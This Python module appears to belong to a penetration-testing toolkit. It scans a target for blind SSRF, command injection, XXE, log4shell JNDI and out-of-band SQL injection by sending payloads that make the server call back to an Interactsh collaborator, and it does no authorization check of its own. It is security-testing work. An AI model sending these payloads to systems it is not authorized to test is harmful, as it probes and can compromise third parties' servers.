"""
Out-of-band (OOB) blind-vulnerability scanner. Confirms the vulnerability
classes that reflected checks miss - blind SSRF, blind RCE, XXE (SYSTEM/OOB),
log4shell-style JNDI, and OOB SQLi - by injecting payloads that make the TARGET
call back to an Interactsh collaborator, then correlating the callback.

A callback proves the server made an attacker-controlled out-of-band request =
a real, confirmed blind finding. The payloads only trigger a benign DNS/HTTP
callback (no data is exfiltrated, nothing destructive). The caller MUST ensure
the target is authorized; this module does not check scope. Degrades gracefully
when no Interactsh server is configured (returns available: False).
"""

from __future__ import annotations

import asyncio
from typing import Any, Dict, List, Optional
from urllib.parse import urlencode, urlparse, urlunparse

# Payload templates per class; {d} is replaced by a per-parameter OOB label
# (label.correlation_id.server) so a callback attributes to the exact param.
_PAYLOADS = {
    "blind_ssrf": "http://{d}/",
    "blind_rce": "$(curl http://{d}/)",
    "xxe_oob": "<!DOCTYPE x [<!ENTITY e SYSTEM 'http://{d}/'>]><x>&e;</x>",
    "jndi_log4shell": "${{jndi:ldap://{d}/x}}",
    "oob_sqli": "');SELECT LOAD_FILE(CONCAT('\\\\\\\\{d}\\\\x'));--",
}


def _with_param(url: str, param: str, value: str) -> str:
    p = urlparse(url)
    q = f"{param}={value}" if not p.query else f"{p.query}&{param}={value}"
    return urlunparse((p.scheme, p.netloc, p.path or "/", p.params, q, p.fragment))


async def run_oob_scan(
    target: str,
    parameters: List[str],
    *,
    client: Any = None,
    http: Any = None,
    settle_seconds: float = 8.0,
    max_params: int = 20,
) -> Dict[str, Any]:
    """Inject OOB payloads for each parameter, then poll the collaborator and
    report confirmed blind findings. `client` (InteractshClient) and `http`
    (HTTPClient) are injectable for tests."""
    if client is None:
        from siorf.attack_engine.interactsh_client import InteractshClient
        client = InteractshClient()
    if not getattr(client, "available", False):
        return {"available": False, "reason": "no Interactsh server configured", "confirmed": [], "sent": 0}
    if not await client.register():
        return {"available": False, "reason": "Interactsh registration failed", "confirmed": [], "sent": 0}

    domain = client.payload_domain()
    if not domain:
        return {"available": False, "reason": "no payload domain after register", "confirmed": [], "sent": 0}

    if http is None:
        from siorf.utils.http_client import HTTPClient
        http = HTTPClient(config={"timeout": 10.0, "max_retries": 1})

    params = [p for p in (parameters or []) if p][:max_params]
    if not params:
        return {"available": True, "confirmed": [], "sent": 0, "reason": "no parameters to test"}

    # label -> (param, payload_class) so a callback maps back to the exact probe.
    label_map: Dict[str, Dict[str, str]] = {}
    sent = 0
    try:
        for pi, param in enumerate(params):
            for cls, template in _PAYLOADS.items():
                label = f"p{pi}{cls.replace('_', '')[:6]}"
                full = f"{label}.{domain}"
                payload = template.format(d=full)
                label_map[label.lower()] = {"parameter": param, "payload_class": cls, "oob_host": full}
                try:
                    await http.get(_with_param(target, param, payload), allow_redirects=False)
                    sent += 1
                except Exception:  # noqa: BLE001
                    continue
    finally:
        close = getattr(http, "close", None)
        if close:
            try:
                await close()
            except Exception:  # noqa: BLE001
                pass

    # Give the target time to perform the out-of-band request, then poll.
    await asyncio.sleep(settle_seconds)
    confirmed: List[Dict[str, Any]] = []
    seen = set()
    try:
        interactions = await client.poll(family="oob")
    except Exception:  # noqa: BLE001
        interactions = []
    for it in interactions or []:
        full_id = str(it.get("full-id") or it.get("unique-id") or "").lower()
        for label, meta in label_map.items():
            if label in full_id and (label, it.get("protocol")) not in seen:
                seen.add((label, it.get("protocol")))
                confirmed.append({
                    **meta,
                    "protocol": it.get("protocol"),
                    "remote_address": it.get("remote-address"),
                    "timestamp": it.get("timestamp"),
                    "evidence": f"Target made an out-of-band {it.get('protocol', '?')} request to {meta['oob_host']}",
                })
    return {
        "available": True, "confirmed": confirmed, "sent": sent,
        "parameters_tested": len(params), "collaborator": domain,
    }
